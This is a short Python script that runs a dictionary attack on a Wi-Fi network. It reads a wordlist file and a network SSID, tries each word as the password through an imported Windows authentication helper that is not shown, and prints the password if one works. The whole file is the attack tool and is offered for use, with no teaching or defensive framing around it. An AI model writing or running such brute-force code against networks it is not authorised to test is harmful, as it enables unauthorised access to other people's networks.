import subprocess
import sys
import os
import time
from Windows_auth_alg import windows_authenticate
from termcolor import colored


max_wait = 1
interval = 0.2

wordlist = input("wordlist file name: ")
ssid = input("network ssid/name: ")

with open(wordlist, "r", encoding="utf-8") as f:
    words = f.readlines()
    for word in words:
        password = word.strip()
        print(f"[ATTEMPT] PASS: {password}")
        if windows_authenticate(ssid, password):
            print(colored(f"[SUCCESSFUL] SSID's PASS: {password}", "green"))
            sys.exit(0)

print(colored("attack completed but no password found.", "red", attrs=["bold"]))
